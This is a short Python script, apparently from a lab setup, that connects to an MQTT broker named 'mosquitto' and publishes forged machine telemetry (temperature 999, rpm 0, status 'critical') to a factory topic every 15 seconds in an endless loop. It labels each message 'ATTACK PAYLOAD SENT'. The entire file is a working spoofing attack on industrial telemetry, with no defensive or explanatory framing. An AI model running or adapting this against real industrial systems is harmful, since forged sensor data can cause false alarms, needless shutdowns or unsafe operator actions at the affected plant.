import json
import time

import paho.mqtt.client as mqtt

BROKER = "mosquitto"
TOPIC = "factory/machine01/telemetry"

client = mqtt.Client()
client.connect(BROKER, 1883, 60)

while True:

    fake_payload = {"temperature": 999, "rpm": 0, "status": "critical"}

    client.publish(TOPIC, json.dumps(fake_payload))

    print("ATTACK PAYLOAD SENT")

    time.sleep(15)
